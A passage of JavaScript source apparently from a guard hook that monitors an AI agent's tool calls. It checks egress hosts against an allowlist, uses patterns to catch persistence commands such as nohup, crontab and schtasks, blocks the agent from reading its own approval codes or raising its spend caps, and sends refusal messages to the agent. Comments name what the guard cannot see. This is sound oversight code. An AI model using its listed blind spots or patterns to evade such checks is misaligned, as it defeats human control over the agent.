    if (readOnly) continue;
    for (const match of segment.matchAll(/\b(?:https?|wss?|ftps?|sftp|ssh|git|rsync|telnet|socks[45][ah]?):\/\/(?:[^\s/@'"`]*@)?(\[[0-9a-f:.]+\]|[^\s/:?#'"`<>)\]\\]+)/gi)) hosts.add(cleanHost(match[1]));
    if (program === "git") { for (const host of gitHosts(shellTokens(rest))) hosts.add(host); continue; }
    if (NETWORK_PROGRAM_WORD.test(program) || /^(plink|pscp|psftp|autossh|mosh|aria2c|lftp|test-netconnection|tnc|start-bitstransfer)$/.test(program)) {
      for (const host of programHosts(program, shellTokens(rest).map(word => word.replace(/^([^(){}]*)[)}].*$/, "$1")), shell)) hosts.add(host);
      continue;
    }
    if (program === "gh") continue;
    for (const pattern of CODE_HOSTS) for (const match of segment.matchAll(pattern)) hosts.add(addressHost(match[1], true) ?? "");
    if (CODE_NETWORK.test(segment)) for (const match of segment.matchAll(CODE_OPTION)) hosts.add(addressHost(match[1], true) ?? "");
  }
  return [...hosts].filter(Boolean);
}

/** Exact host, or "*.example.com" for example.com and every subdomain. Local hosts always pass. */
export function hostAllowed(host, allowHosts = []) {
  const name = cleanHost(host);
  if (LOCAL_HOSTS.has(name)) return true;
  return (Array.isArray(allowHosts) ? allowHosts : [allowHosts]).some(entry => {
    const rule = cleanHost(entry);
    if (!rule) return false;
    if (rule.startsWith("*.")) { const base = rule.slice(2); return name === base || name.endsWith(`.${base}`); }
    return name === rule;
  });
}

/** Egress control is on with denyAll: true or a non-empty allowHosts list. */
export function egressActive(egress) {
  return Boolean(egress) && (egress.denyAll === true || (Array.isArray(egress.allowHosts) && egress.allowHosts.length > 0));
}
/** The first host outside the allowlist, or null (also null when egress control is off). */
export function blockedHost(hosts, egress) {
  if (!egressActive(egress)) return null;
  return hosts.find(host => !hostAllowed(host, egress.allowHosts ?? [])) ?? null;
}

// Commands that start something meant to keep running outside the agent's supervision.
export const BACKGROUND_DAEMON = [
  { label: "nohup ... &", test: /\bnohup\b[^\n]*(?<![&>|<])&(?![&>\d])/i },
  { label: "setsid", test: /(^|[\s;(])setsid\s+\S/i },
  { label: "crontab", test: /(^|[\s;(])crontab\b(?!\s+-l\b)/i },
  { label: "schtasks /create", test: /\bschtasks(\.exe)?\b[^\n]*\s\/create\b/i },
  { label: "Register-ScheduledTask", test: /\bregister-scheduledtask\b/i },
  { label: "systemctl enable", test: /\bsystemctl\b[^\n]*\senable\b/i },
  { label: "launchctl load", test: /\blaunchctl\s+(load|bootstrap|submit)\b/i },
  { label: "disown", test: /(^|[\s;&(])disown\b/i },
  { label: "Start-Process -WindowStyle Hidden", test: /\bstart-process\b[^\n]*-windowstyle\s+['"]?hidden\b/i },
];
/** The first persistent background-execution pattern in a command, or null. Commands that only print or search text are skipped. */
export function backgroundDaemon(source) {
  for (const segment of commandSegments(String(source ?? ""))) {
    if (READ_ONLY_PROGRAM.test(programOf(segment))) continue;
    const found = BACKGROUND_DAEMON.find(({ test }) => test.test(segment));
    if (found) return found.label;
  }
  return null;
}

// ---------- boundary rules (all opt-in: off unless configured) ----------
// approval_isolation: the agent cannot fetch its own approval codes or change its own caps and policy files.
// spend_vault: a per-call and a total USD cap on the amount fields of a call. action_ttl: expired or stale actions die unsent.
// allowed_commands: shell commands that are not on an exact list need a human (or are refused).
// write_boundary: files change through the edit tools only, not through python -c, sed -i, a heredoc or a redirect.
// They read the text and fields of the proposed call, nothing else: a program that does these things by itself is not seen.
const listOfText = value => (Array.isArray(value) ? value : typeof value === "string" ? [value] : []).map(String).map(item => item.trim()).filter(Boolean);
const option = (source, snake) => source?.[snake] ?? source?.[snake.replace(/_([a-z])/g, (_, letter) => letter.toUpperCase())];

// The lowest of the limits that are set, or null. NaN (a limit that cannot be read) wins, and refuses.
const strictest = values => { const set = values.filter(value => value !== undefined && value !== null).map(Number); return set.length ? Math.min(...set) : null; };

/** Reads the boundary options, in snake_case (as in agentleisure.yaml and the Guard API) or camelCase. An option that is off comes back null.
 *  perCallCapUsd is spend_vault.max_per_call_usd and actionTtlSec is action_ttl.max_age_ms in seconds; with both forms the lower limit counts. */
export function boundaryRules(options = {}) {
  const isolation = option(options, "approval_isolation");
  const vault = option(options, "spend_vault");
  const ttlSec = option(options, "action_ttl_sec") ?? null;
  const ttlOption = option(options, "action_ttl");
  const ttlOn = ttlOption === true || (ttlOption && typeof ttlOption === "object" && ttlOption.enabled !== false);
  const ttl = ttlSec === null ? ttlOption : { now_ms: ttlOn ? option(ttlOption, "now_ms") : null, max_age_ms: strictest([Number(ttlSec) * 1000, ttlOn ? option(ttlOption, "max_age_ms") : null]) };
  const commands = listOfText(option(options, "allowed_commands"));
  const maxPerCall = strictest([option(vault, "max_per_call_usd"), option(options, "per_call_cap_usd")]);
  const maxTotal = option(vault, "max_total_usd") ?? null;
  return {
    writes: writeBoundaryRule(options),
    isolation: isolation === true || (isolation && typeof isolation === "object" && isolation.enabled !== false) ? { policyFiles: listOfText(option(isolation, "policy_files")) } : null,
    // Number() on purpose: a cap that is not a number becomes NaN, and a NaN cap refuses every amount instead of none.
    vault: maxPerCall === null && maxTotal === null ? null
      : { maxPerCall: maxPerCall === null ? null : Number(maxPerCall), maxTotal: maxTotal === null ? null : Number(maxTotal), spent: Math.max(0, Number(option(vault, "spent_usd") ?? 0)) },
    ttl: ttl === true || (ttl && typeof ttl === "object" && ttl.enabled !== false) ? { now: option(ttl, "now_ms") ?? null, maxAge: option(ttl, "max_age_ms") ?? null } : null,
    commands: commands.length ? { list: commands, deny: option(options, "allowed_commands_mode") === "deny" } : null,
  };
}

const SHELL_TOOL = /(^|[^a-z])(bash|zsh|sh|pwsh|powershell|shell|terminal)([^a-z]|$)|(^|[^a-z])(exec|cmd|(exec|execute|run)_?command)$/i;
const FILE_WRITE_TOOL = /^(write|edit|multiedit|notebookedit|apply_patch|str_replace\w*)$|(^|[^a-z])(write|edit|create|update|append|delete|remove|move|rename|patch|replace|save|put)[a-z]*[^a-z]([a-z]+[^a-z])*(file|files|notebook|text|contents?)$/i;
const PATH_KEY = /^(file|path|filename|filepath|notebookpath|target|targetfile|destination|dest|source|src|from|to|directory|dir|folder|paths|files|uri|url)$/;
const plainKey = key => String(key).toLowerCase().replace(/[_\-\s]/g, "");
const parsed = value => { if (typeof value !== "string" || !/^\s*[[{]/.test(value)) return value; try { return JSON.parse(value); } catch { return value; } };

// The command line of a shell call: a string, { command }, or an argv array (["bash", "-lc", "npm test"]).
function shellCommand(tool, args) {
  if (!SHELL_TOOL.test(String(tool ?? ""))) return null;
  let value = Array.isArray(args) && args.length === 1 ? args[0] : args;
  if (value && typeof value === "object" && !Array.isArray(value)) value = value.command ?? value.cmd ?? value.script ?? value.input;
  if (Array.isArray(value)) value = DB_CLIENT.test(String(value[0] ?? "")) ? argvLine(value) : /^-\w*c$/.test(String(value[1] ?? "")) && value.length === 3 ? value[2] : value.join(" ");
  return typeof value === "string" ? value : "";
}
// Every [key, value] pair of the arguments, JSON strings opened up.
function fieldsOf(value, depth = 0, key = "") {
  const node = parsed(value);
  if (depth > 6) return [];
  if (node === null || typeof node !== "object") return [[key, node]];
  return (Array.isArray(node) ? node.map(item => [key, item]) : Object.entries(node)).flatMap(([name, item]) => fieldsOf(item, depth + 1, name));
}

// ---------- MCP tool calls ----------
// An MCP tool can name its arguments anything, so paths, command lines and addresses are found by field name, in nested
// objects, lists and JSON strings too. The hook runs each one through the rule it already has for that kind of thing.
// A field with an unusual name, or a value put together inside the server, is not seen.
/** mcp__server__tool (Claude Code, Codex) or MCP:tool (Cursor). @param {unknown} tool */
export const isMcpTool = tool => /^mcp(?:__|:)/i.test(String(tool ?? ""));
const TEXT_FIELD = /^(content|contents|filecontents?|filetext|text|body|message|description|title|prompt|comment|summary|notes?|html|markdown|code|patch|diff|(old|new)(string|str|text|source|content))$/;
const WHOLE_TEXT = /^(content|contents|filecontents?|filetext|text)$/;
const NEW_TEXT = /^new(string|str|text|source|content)$/;
const OLD_TEXT = /^old(string|str|text|source|content)$/;
const PATH_FIELD = /^((file|full|local|abs|absolute|relative|target|source|src|dest|destination|output|out|input|save|old|new|notebook|folder|dir|directory)?(path|file|filename)s?|pathname|notebook|folders?|dirs?|director(y|ies))$/;
// Also used for people, places and names, so the value has to look like a path.
const LOOSE_PATH_FIELD = /^(target|source|src|dest|destination|from|to|output|uris?)$/;
const LOOKS_LIKE_PATH = /^(~|\.{0,2}[\\/]|[a-z]:[\\/])|^[^\s@]*[\\/][^\s@]*$|^[^\s@]*\.[a-z0-9]{1,12}$/i;
const COMMAND_FIELD = /^(command|cmd|commandline|shellcommand|script)$/;
const COMMAND_LIST_FIELD = /^(commands|cmds|scripts)$/;
const ARGS_FIELD = /^(args|argv|arguments|commandargs)$/;
const WORKDIR_FIELD = /^(cwd|workdir|workingdir|workingdirectory|currentdirectory)$/;
const HOST_FIELD = /^((remote|target|server|proxy|smtp|db)?host(name)?s?)$/;
const ADDRESS_FIELD = /^(\w*urls?|endpoints?|href|webhook|proxy|uris?)$/;
const WEB_SCHEME = /^(https?|wss?|ftps?|sftp|ssh|git|rsync|telnet|socks[45][ah]?):/i;
const DESTINATION_FIELD = /^(to|dest|destination|new|target|output|out|save)/;
// The path in these servers' calls is one in a remote repository, not on this disk, unless it is absolute.
const REPOSITORY_SERVER = /git(hub|lab|ea)|bitbucket|devops/i;
const EDITOR_COMMAND = /^(view|create|str_replace|insert|undo_edit)$/;
const PROGRAM_TOOL = /(?:^|[_-])(git|gh|kubectl|docker|aws|gcloud|az|terraform|npm|psql)$/i;
const ACTIONS = [
  ["delete", /^(delete|remove|rm|rmdir|unlink|erase|trash|destroy)$/], ["move", /^(move|rename|mv)$/], ["copy", /^(copy|cp|duplicate)$/],
  ["change", /^(write|edit|create|update|append|patch|replace|save|put|insert|set|modify|truncate|overwrite|mkdir|touch|chmod|apply|download|export|extract|install|restore|revert|format|fix|scaffold|generate)$/],
  ["send", /^(upload|send|attach|post|publish|share|email|mail)$/],
  ["read", /^(read|get|list|ls|search|find|view|show|stat|info|tree|cat|open|head|tail|describe|query|fetch|load|grep|glob|diff|exists|analy[sz]e|count|check|validate|inspect|status|log|lookup|browse|preview|summari[sz]e)$/],
];
const shellQuoted = value => { const plain = String(value); return /^[\w@%+=:,./\\~*$-]+$/.test(plain) ? plain : `'${plain.replace(/'/g, "'\\''")}'`; };
const scalarList = value => Array.isArray(value) && value.length > 0 && value.every(item => item !== null && typeof item !== "object");
const argvLine = argv => (argv.length === 3 && /^-\w*c$/.test(String(argv[1])) && !DB_CLIENT.test(String(argv[0])) ? String(argv[2]) : argv.map(shellQuoted).join(" "));

// The host an address field names, or null. A bare name ("build-box") counts only in a field that holds hosts.
function fieldHost(value, bare) {
  const address = String(value).trim().replace(/[\t\r\n]/g, "");
  if (WEB_SCHEME.test(address)) { try { return cleanHost(new URL(address).hostname) || null; } catch { return egressHosts(address)[0] ?? null; } }
  return addressHost(address.replace(/^\/\//, ""), bare);
}
function filePath(value) {
  if (!/^file:/i.test(value)) return value;
  let path = value.replace(/^file:(\/\/(localhost)?(?=\/))?/i, "");
  try { path = decodeURIComponent(path); } catch { /* not encoded */ }
  return path.replace(/^\/+(?=[a-z]:)/i, "");
}

/** What an MCP call names. `action`: delete, move, copy, change, send or read, from the tool's own name ("unknown" when it says
 *  nothing); `to`: where a moved or copied file goes; `removed`/`added`: the text of an edit; `whole`: `added` is the entire file.
 *  @param {unknown} tool @param {unknown} args
 *  @returns {{ files: { action: string, path: string, field: string, to?: string, removed: string, added: string, whole: boolean }[],
 *    commands: { line: string, cwd: string | null, field: string }[], addresses: { value: string, host: string, field: string }[] }} */
export function mcpFields(tool, args) {
  const [, server = "", ...rest] = String(tool ?? "").split(/__|:/);
  const base = rest.length ? rest.join("_") : server;
  const repository = rest.length > 0 && REPOSITORY_SERVER.test(server);
  const verbs = base.replace(/([a-z0-9])([A-Z])/g, "$1 $2").toLowerCase().split(/[^a-z0-9]+/);
  // Staging or committing a file does not change it.
  const named = /^git_(add|stage|commit|branch|blame)/i.test(base) ? "read" : ACTIONS.find(([, pattern]) => verbs.some(verb => pattern.test(verb)))?.[0] ?? "unknown";
  const out = { files: [], commands: [], addresses: [] };
  const strings = value => (Array.isArray(value) ? value : [value]).filter(item => typeof item === "string" && item.trim());

  const visit = (value, depth) => {
    const node = parsed(value);
    if (depth > 8 || node === null || typeof node !== "object") return;
    if (Array.isArray(node)) { for (const item of node) visit(item, depth + 1); return; }
    const fields = Object.entries(node).map(([key, item]) => [plainKey(key), item, key]);
    const text = (pattern, list = fields) => list.filter(([key]) => pattern.test(key)).flatMap(([, item]) => strings(item));

    // Command lines: { command, args }, an argv list, or a list of commands.
    const lines = [];
    let argv = null;
    for (const [key, item, field] of fields) {
      if (COMMAND_FIELD.test(key)) { if (typeof item === "string" && item.trim()) lines.push([item, field]); else if (scalarList(item)) lines.push([argvLine(item), field]); }
      else if (COMMAND_LIST_FIELD.test(key)) for (const line of strings(item)) lines.push([line, field]);
      else if (ARGS_FIELD.test(key) && (scalarList(item) || (typeof item === "string" && item.trim() && typeof parsed(item) !== "object"))) argv = [item, field];
    }
    const editor = lines.length > 0 && EDITOR_COMMAND.test(lines[0][0]) && fields.some(([key, item]) => PATH_FIELD.test(key) && typeof item === "string") ? lines.shift()?.[0] : null;
    if (argv) {
      const [items, field] = argv;
      if (!lines.length) lines.push([Array.isArray(items) ? argvLine(items) : items, field]);
      else if (Array.isArray(items) && !/\s/.test(lines[0][0].trim())) lines[0][0] = argvLine([lines[0][0].trim(), ...items]);
      else lines[0][0] += ` ${Array.isArray(items) ? items.map(shellQuoted).join(" ") : items}`;
    }
    const program = PROGRAM_TOOL.exec(base)?.[1].toLowerCase(); // kubectl({ command: "delete ns shop" })
    const cwd = text(WORKDIR_FIELD)[0] ?? (lines.length ? text(/^(directory|dir|folder)$/)[0] : null) ?? null;
    for (const [line, field] of lines) out.commands.push({ line: program && invocation(line).program !== program ? `${program} ${line}` : line, cwd, field });

    // Paths, with the text the call would put there.
    const edits = fields.filter(([key]) => /^(edits|changes|replacements)$/.test(key)).flatMap(([, item]) => { const list = parsed(item); return Array.isArray(list) ? list : []; })
      .filter(item => item && typeof item === "object").map(item => Object.entries(item).map(([key, inner]) => [plainKey(key), inner]));
    const removed = [...text(OLD_TEXT), ...edits.flatMap(edit => text(OLD_TEXT, edit))].join("\n");
    const replaced = [...text(NEW_TEXT), ...edits.flatMap(edit => text(NEW_TEXT, edit))];
    const written = text(WHOLE_TEXT);
    const change = { removed, added: [...replaced, ...written].join("\n"), whole: written.length > 0 && !replaced.length && !removed && !verbs.some(verb => /^(append|insert|add)$/.test(verb)) };
    const action = editor ? (editor === "view" ? "read" : "change") : named === "unknown" && change.added ? "change" : named;
    const from = []; const to = [];
    for (const [key, item, field] of fields) {
      const loose = LOOSE_PATH_FIELD.test(key);
      const address = ADDRESS_FIELD.test(key); const bare = HOST_FIELD.test(key);
      if (!loose && !address && !bare && !PATH_FIELD.test(key)) continue;
      const list = parsed(item);
      for (const entry of strings(list)) {
        const web = WEB_SCHEME.test(entry.trim());
        if (address || bare || web) { const host = fieldHost(entry, bare); if (host && (!loose || web)) out.addresses.push({ value: entry.trim(), host, field }); }
        if (web || bare || (address && !loose) || (/^[a-z][a-z0-9+.-]+:\/\//i.test(entry) && !/^file:/i.test(entry))) continue;
        const path = filePath(entry.trim());
        if ((loose && !LOOKS_LIKE_PATH.test(path)) || (lines.length && /^(directory|dir|folder)$/.test(key))) continue;
        if (repository && !/^(~|[\\/]|[a-z]:[\\/])/i.test(path)) continue;
        (DESTINATION_FIELD.test(key) ? to : from).push({ path, field });
      }
    }
    if ((action === "move" || action === "copy") && from.length && to.length) for (const item of from) out.files.push({ action, ...item, to: to[0].path, ...change });
    else for (const item of [...from, ...to]) out.files.push({ action: action === "move" || action === "copy" ? "change" : action, ...item, ...change });
    for (const patch of text(/^(patch|diff)$/)) for (const match of patch.matchAll(/^(?:\+\+\+ (?:b\/)?|--- (?:a\/)?|\*\*\* (?:(?:Update|Add|Delete) File|Move to):\s*)([^\t\r\n]+)/gm))
      if (match[1].trim() !== "/dev/null" && !repository) out.files.push({ action: "change", path: match[1].trim(), field: "patch", removed: "", added: "", whole: false });

    for (const [key, item] of fields) if (!TEXT_FIELD.test(key)) visit(item, depth + 1);
  };
  visit(args, 0);
  const unique = (list, keyOf) => { const seen = new Set(); return list.filter(item => { const key = keyOf(item); if (seen.has(key)) return false; seen.add(key); return true; }); };
  return { files: unique(out.files, item => JSON.stringify([item.action, item.path, item.to, item.removed, item.added])), commands: unique(out.commands, item => JSON.stringify([item.line, item.cwd])), addresses: unique(out.addresses, item => item.value) };
}

// The hosts of one call: a shell tool's command line is read as one, an MCP call's command and host fields too, the rest as text.
const callHosts = (tool, args, text) => {
  const command = shellCommand(tool, args);
  const named = isMcpTool(tool) ? mcpFields(tool, args) : null;
  return [...new Set([...egressHosts(text), ...(command === null ? [] : egressHosts(command, { shell: true })),
    ...(named ? [...named.addresses.map(item => item.host), ...named.commands.flatMap(item => egressHosts(item.line, { shell: true }))] : [])])];
};

// ----- approval isolation
const CODE_WORDS = "(?:codes?|tokens?|pins?|passcodes?|passwords?|(?:backup|recovery)[-_ ]?codes?)";
const CODE_TERM = new RegExp(`(?<![a-z])(?:(?:approval|escalation|verification|confirmation|security|login|one[-_ ]?time|auth(?:entication|orization)?)[-_ ]?${CODE_WORDS}|otps?|totp|2fa|mfa)(?![a-z])|\\b(?:spend(?:ing)?|budget)[-_ ]?(?:limit|cap)\\b[^\\n]*\\bapprov|\\bapprov[^\\n]*\\b(?:spend(?:ing)?|budget)[-_ ]?(?:limit|cap)\\b`, "i");
const DATA_FILE = "(?:\\.(?:txt|json|log|eml|csv|ya?ml|key|secret|html?))";
// approval_code.txt, .approval-token, 2fa_backup_codes.txt, otp.txt; source files such as otp.ts or approval_code.py do not match.
const CODE_FILE = new RegExp(`^\\.?(?:(?:[\\w]+[-_.])?(?:approval|escalation|verification|confirmation|one[-_]?time|otp|totp|2fa|mfa)[-_.]?${CODE_WORDS}${DATA_FILE}?|(?:otp|totp|2fa|mfa)${DATA_FILE})$`, "i");
const MAIL_TOOL = /(mail|inbox|imap|outlook|slack|discord|telegram|whatsapp|sms|teams|message|chat|notification)/i;
const SEND_TOOL = /(send|post|reply|create|draft|write|notify|delete|compose|publish)/i;
const CODE_TOOL = /(get|read|fetch|list|search|retrieve|generate)[^a-z]?.*(approval|escalation|otp|totp|2fa|mfa)[^a-z]?(codes?|tokens?|pins?)?$/i;
const MAIL_PLACE = /\/var\/(spool\/)?mail|(^|[\s/\\"'~=])(\.?maildir|inbox|\.thunderbird)([/\\\s"']|$)|~[/\\]mail\b|\.(mbox|eml|pst)\b|\b(mail\.google|gmail\.googleapis|outlook\.(office|live)|graph\.microsoft|slack|api\.telegram|discord)\.\w+/i;
const SOURCE_PATH = /\.(ts|tsx|js|jsx|mjs|cjs|py|go|rb|rs|java|kt|php|cs|swift|vue|svelte|css|md|mdx)$|^(\.\/)?(src|app|lib|tests?|packages|components|docs|spec)([/\\]|$)/i;
const MAIL_PROGRAM = /^(mail|mailx|mutt|neomutt|himalaya|notmuch|gmailctl)$/i;
const SEARCH_PROGRAM = /^(grep|egrep|fgrep|rg|ag|ack|findstr|select-string|sls)$/i;
const PRINT_PROGRAM = /^(echo|printf|write-output|write-host|ls|dir)$/i;
const INLINE_PROGRAM = /^(sh|bash|zsh|dash|pwsh|powershell|node|python3?|ruby|perl|cmd|eval)(\.exe)?$/i;
const WRITE_PROGRAM = /^(rm|mv|cp|tee|truncate|chmod|chown|ln|touch|dd|install|unlink|set-content|add-content|clear-content|out-file|remove-item|move-item|copy-item|rename-item|new-item|ni|ri|mi|del|erase|move|copy|ren|sc)$/i;
const POLICY_FILE = /^(agentleisure\.ya?ml|agentleisure\.policy\.json|\.?spend(ing)?[-_]?(limits?|caps?|policy)(\.(json|ya?ml|txt|toml|ini|env))?)$/i;
const CAP_NAME = "(?:spend(?:ing)?|budget)[-_ ]?(?:limit|cap)|max[-_]?(?:per[-_]?call|total)[-_]?usd";
const CAP_KEY = /^(spend(ing)?|budget)(limit|cap)(usd)?$|^max(percall|total)usd$/;
const CHANGE_CAP_TOOL = /(set|update|raise|increase|change|edit|modify|patch|bump|override|disable|remove|approve)[^a-z]?.*(spend|spending|budget)[^a-z]?(limit|cap)/i;
const CHANGE_TOOL = /(set|update|raise|increase|change|edit|modify|patch|config|save|put)/i;

const baseName = path => String(path).trim().replace(/[/\\]+$/, "").split(/[/\\:=@]/).pop() ?? "";
const slashed = path => String(path).trim().replace(/\\/g, "/").replace(/^\.\//, "");
const isCodeFile = path => CODE_FILE.test(baseName(path));
function isPolicyFile(path, extra) {
  const full = slashed(path);
  return POLICY_FILE.test(baseName(full)) || isCodeFile(full) || /(^|[/=:@])\.agentleisure(\/|$)/.test(full)
    || extra.some(entry => { const own = slashed(entry); return full === own || full.endsWith(`/${own}`); });
}
const READS_CODE = "This reads the agent's own approval codes. Approval must come from a person outside the agent's reach: stop, and ask the user.";
const EDITS_CAP = "This changes the agent's own spending cap or guard policy. Only the user may change it: stop, and ask them.";

// What one simple command would change, read from its text: the files it redirects to, and the paths it writes, moves or deletes.
function segmentChanges(segment) {
  const program = programOf(segment);
  const inline = INLINE_PROGRAM.test(program);
  const tokens = stripLead(segment).match(/"[^"]*"|'[^']*'|[^\s"'<>]+/g) ?? [];
  let words = tokens.slice(1).map(word => word.replace(/^["'@]+|["']$/g, ""));
  // The first plain argument of a search program is the pattern, not a file.
  if (SEARCH_PROGRAM.test(program)) { const at = words.findIndex(word => !word.startsWith("-")); words = words.filter((_, index) => index !== at); }
  if (inline) words = words.flatMap(word => word.match(/[\w.$~:/\\-]+/g) ?? []);
  // Quoted text is data unless it is the target of a redirect.
  const bare = segment.replace(/(>{1,2}\s*)?("[^"]*"|'[^']*')/g, (match, redirect) => (redirect ? match : "''"));
  const targets = [...bare.matchAll(/>{1,2}\s*["']?([^\s"'<>&|]+)/g)].map(match => match[1]);
  const inPlace = /^(sed|perl|ruby)$/i.test(program) && /\s-\w*i|--in-place/.test(segment);
  const gitWrite = /^git$/i.test(program) && /\bgit\s+(-\S+\s+)*(checkout|restore|rm|mv)\b/i.test(segment);
  const codeWrite = inline && /writeFile|appendFile|unlink|rename|write_text|copyFile|rmSync|open\([^)]*,\s*["'][wa+]|\b(rm|mv|cp|tee|sed\s+-\w*i|set-content|out-file|remove-item)\b|>/i.test(segment);
  const paths = WRITE_PROGRAM.test(program) || inPlace || gitWrite || codeWrite ? words.filter(word => !word.startsWith("-")) : [];
  // Copying a file somewhere else is fine; copying over it is not.
  return { program, inline, tokens, words, targets, changed: /^(cp|copy|copy-item)$/i.test(program) ? paths.slice(-1) : paths };
}

function isolateShell(command, extra) {
  for (const segment of commandSegments(command)) {
    const { program, inline, tokens, words, targets, changed } = segmentChanges(segment);
    if (PRINT_PROGRAM.test(program) && !segment.includes(">")) continue;
    if (targets.some(path => isPolicyFile(path, extra))) return EDITS_CAP;
    if (PRINT_PROGRAM.test(program)) continue;
    if (changed.some(path => isPolicyFile(path, extra))) return EDITS_CAP;
    if (/\bagentleisure-guard(\.mjs)?\b[^\n]*\binit\b[^\n]*--force\b/i.test(segment)) return EDITS_CAP;
    if (!READ_ONLY_PROGRAM.test(program) && !/^(git|gh)$/i.test(program)
      && new RegExp(`\\b(set|update|raise|increase|config|patch|put|post|-d|--data[\\w-]*)\\b[^\\n]*(${CAP_NAME})["']?[\\s=:]+["']?\\$?\\d`, "i").test(segment)) return EDITS_CAP;

    if (words.some(isCodeFile) && !/^(npm|pnpm|yarn|npx|bun)$/i.test(program)) return READS_CODE;
    if (/\boathtool\b/i.test(segment) || /^op$/i.test(program) && /\botp\b/i.test(segment)) return READS_CODE;
    if (approvalLink(segment)) return READS_CODE;
    const reader = READ_ONLY_PROGRAM.test(program) || NETWORK_PROGRAM_WORD.test(program) || MAIL_PROGRAM.test(program) || inline || /^(find|awk|sed|strings|cp|tar|base64)$/i.test(program);
    if (reader) {
      const places = tokens.map(word => word.replace(/^["']|["']$/g, "")).filter(word => !SOURCE_PATH.test(word)).join(" ");
      if ((MAIL_PROGRAM.test(program) || MAIL_PLACE.test(places)) && CODE_TERM.test(decoded(segment))) return READS_CODE;
    }
  }
  return null;
}
const decoded = value => String(value).replace(/%20|\+/g, " ");
// An approval link is for the person who got it, e.g. https://agentleisure.com/approve/<token>.
const approvalLink = value => [...String(value).matchAll(/\bhttps?:\/\/([^\s/"'`]+)\/(?:[^\s"'`]*\/)?approve(?:\/|\?|$)/gi)].some(match => !LOCAL_HOSTS.has(cleanHost(match[1].replace(/:\d+$/, ""))));

/** Why this call would let the agent approve itself (read an approval code, or change its caps or policy), or null.
 *  @param {{ tool?: string, args?: unknown }} call @param {{ policyFiles?: string[] }} [rule] */
export function selfApproval({ tool = "", args } = {}, { policyFiles = [] } = {}) {
  const command = shellCommand(tool, args);
  if (command !== null) return isolateShell(command, policyFiles);
  const fields = fieldsOf(args);
  const patch = fields.map(([, value]) => value).find(value => typeof value === "string" && /^\*\*\* Begin Patch/m.test(value));
  if (patch) return [...patch.matchAll(/^\*\*\* (?:(?:Update|Add|Delete) File|Move to):\s*(.+?)\s*$/gm)].some(match => isPolicyFile(match[1], policyFiles)) ? EDITS_CAP : null;
  const paths = fields.filter(([key, value]) => typeof value === "string" && (key === "" || PATH_KEY.test(plainKey(key)))).map(([, value]) => value);
  const writes = FILE_WRITE_TOOL.test(tool);
  if (writes) return paths.some(path => isPolicyFile(path, policyFiles)) ? EDITS_CAP : null;
  if (paths.some(isCodeFile) || CODE_TOOL.test(tool)) return READS_CODE;
  if (CHANGE_CAP_TOOL.test(tool)) return EDITS_CAP;
  if (CHANGE_TOOL.test(tool) && fields.some(([key]) => CAP_KEY.test(plainKey(key)))) return EDITS_CAP;
  const text = scanText(args);
  if (SEND_TOOL.test(tool)) return null;
  if (paths.some(approvalLink)) return READS_CODE;
  const mail = MAIL_TOOL.test(tool) || paths.some(path => !SOURCE_PATH.test(path) && MAIL_PLACE.test(path));
  return mail && CODE_TERM.test(decoded(text)) ? READS_CODE : null;
}

// ----- spend vault
const AMOUNT_KEY = /^((amount|price|value|spend|cost|total)(usdc?)|amount|spend|usdc?)$/;
const TEXT_AMOUNT = /(?<![\w-])(?:--)?["']?((?:amount|price|value|spend|cost|total)[_-]?usdc?|amount|spend|usdc?)["']?\s*[:=\s]\s*["']?(-?\$?\d[\d.,]*(?:e\d+)?)/gi;
// 12, "12.50", "$1,200", "25 USDC". Anything else is NaN: an amount that cannot be read is refused, not ignored.
function usd(value) {
  if (typeof value === "number") return Math.abs(value);
  const plain = String(value).replace(/usdc?|[$\s]/gi, "").replace(/[.,]$/, "");
  return /^-?(\d{1,3}(,\d{3})+|\d+)(\.\d+)?(e\d+)?$/i.test(plain) ? Math.abs(Number(plain.replace(/,/g, ""))) : NaN;
}
const largest = values => values.reduce((top, value) => (top === null ? value : Math.max(top, value)), null);
function amountIn(value, depth = 0) {
  const node = parsed(value);
  if (depth > 6 || node === null || typeof node !== "object") return null;
  if (Array.isArray(node)) { const found = node.map(item => amountIn(item, depth + 1)).filter(item => item !== null); return found.length ? found.reduce((sum, item) => sum + item, 0) : null; }
  const found = [];
  for (const [key, item] of Object.entries(node)) {
    if (AMOUNT_KEY.test(plainKey(key)) && (typeof item === "number" || (typeof item === "string" && item.trim()))) found.push(usd(item));
    else { const inner = amountIn(item, depth + 1); if (inner !== null) found.push(inner); }
  }
  const currency = Object.entries(node).find(([key, item]) => /^(currency|asset)$/.test(plainKey(key)) && typeof item === "string" && item.trim())?.[1];
  // Another currency cannot be compared with a USD cap.
  if (found.length && currency && !/^\s*(\$|usdc?)\s*$/i.test(currency)) return NaN;
  return largest(found);
}
/** The USD a call would spend, from its amount fields: null when it names none, NaN when it names one that cannot be read.
 *  An object counts its largest amount once, a list adds up. File edits and commands that only print or search are skipped.
 *  @param {{ tool?: string, args?: unknown }} call @returns {number | null} */
export function spendAmount({ tool = "", args } = {}) {
  if (FILE_WRITE_TOOL.test(tool)) return null;
  const textual = source => { const found = [...source.matchAll(TEXT_AMOUNT)].map(match => usd(match[2])); return largest(found); };
  const command = shellCommand(tool, args);
  if (command !== null) {
    const found = commandSegments(command).filter(part => !READ_ONLY_PROGRAM.test(programOf(part)) && !/^(git|gh)$/.test(programOf(part))).map(textual).filter(item => item !== null);
    return found.length ? found.reduce((sum, item) => sum + item, 0) : null;
  }
  const value = parsed(args);
  return typeof value === "string" ? textual(value) : amountIn(value);
}
/** Why the vault refuses this amount, or null. */
export function vaultRefusal(amount, vault) {
  if (!vault || amount === null) return null;
  const money = value => `$${Number(value.toFixed(6))}`;
  const within = (value, cap) => Math.round(value * 1e6) <= Math.round(cap * 1e6);
  if (Number.isNaN(amount)) return "This call names an amount that cannot be read as USD, so it cannot be checked against the spending cap. Tell the user instead.";
  if (vault.maxPerCall !== null && !within(amount, vault.maxPerCall)) return `This call would spend ${money(amount)}, over the per-call cap of ${money(vault.maxPerCall)}. Do not split it into smaller calls; ask the user.`;
  if (vault.maxTotal !== null && !within(vault.spent + amount, vault.maxTotal)) return `This call would spend ${money(amount)} on top of ${money(vault.spent)} already spent, over the total cap of ${money(vault.maxTotal)}. Stop spending, and tell the user.`;
  return null;
}

// ----- action TTL
const TIME_KEY = /^(expiresat|createdat)(ms)?$/;
const TEXT_TIME = /(?<![a-z])(expires[_-]?at|created[_-]?at)([_-]?ms)?["']?\s*[:=\s]\s*["']?(\d{4}-\d\d-\d\d(?:[T ][\d:.]+(?:Z|[+-]\d\d:?\d\d)?)?|\d{9,})/gi;
